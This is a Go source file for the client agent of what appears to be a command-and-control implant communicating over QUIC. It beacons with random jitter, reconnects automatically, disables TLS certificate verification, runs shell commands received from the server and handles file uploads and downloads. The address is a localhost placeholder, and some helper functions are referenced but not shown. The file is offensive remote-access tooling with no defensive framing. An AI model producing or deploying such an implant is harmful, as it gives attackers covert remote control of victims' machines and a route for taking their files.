package main

import (
	"context"
	"crypto/tls"
	"fmt"
	"math/rand"
	"time"

	"github.com/quic-go/quic-go"
	"quic_listener/shared"
)

const (
	serverAddr     = "127.0.0.1:4433"
	beaconBase     = 30 * time.Second
	beaconJitter   = 15 * time.Second
	reconnectBase  = 5 * time.Second
	reconnectMax   = 5 * time.Second
)

func main() {
	for {
		connect()
		jitter := time.Duration(rand.Int63n(int64(reconnectMax)))
		wait := reconnectBase + jitter
		fmt.Printf("[*] Reconnecting in %s...\n", wait)
		time.Sleep(wait)
	}
}

func connect() {
	tlsConfig := &tls.Config{
		InsecureSkipVerify: true,
		NextProtos:         []string{"h3"},
	}

	conn, err := quic.DialAddr(context.Background(), serverAddr, tlsConfig, &quic.Config{
		MaxIdleTimeout:  30 * time.Second,
		KeepAlivePeriod: 10 * time.Second,
	})
	if err != nil {
		fmt.Println("[!] Dial error:", err)
		return
	}
	defer conn.CloseWithError(0, "bye")

	stream, err := conn.OpenStreamSync(context.Background())
	if err != nil {
		fmt.Println("[!] Stream error:", err)
		return
	}

	shared.WriteMessage(stream, shared.Message{
		Type:    shared.MsgBeacon,
		Payload: []byte("hello"),
	})

	fmt.Println("[+] Connected to", serverAddr)

	go beaconLoop(stream)
	cmdLoop(stream)
}

func beaconLoop(stream *quic.Stream) {
	for {
		jitter := time.Duration(rand.Int63n(int64(beaconJitter)))
		time.Sleep(beaconBase + jitter)

		err := shared.WriteMessage(stream, shared.Message{
			Type:    shared.MsgBeacon,
			Payload: []byte("ping"),
		})
		if err != nil {
			return
		}
	}
}

func cmdLoop(stream *quic.Stream) {
	var upload *UploadState

	for {
		msg, err := shared.ReadMessage(stream)
		if err != nil {
			fmt.Println("[!] Connection lost")
			return
		}

		if upload != nil {
			handleUploadChunk(upload, msg, stream)
			if upload.Done {
				upload = nil
			}
			continue
		}

		switch msg.Type {
		case shared.MsgShellCmd:
			output := executeShell(string(msg.Payload))
			shared.WriteMessage(stream, shared.Message{
				Type:    shared.MsgShellOutput,
				Payload: []byte(output),
			})

		case shared.MsgUploadReq:
			upload = startUpload(msg, stream)

		case shared.MsgDownloadReq:
			handleDownload(stream, string(msg.Payload))

		case shared.MsgExit:
			return
		}
	}
}
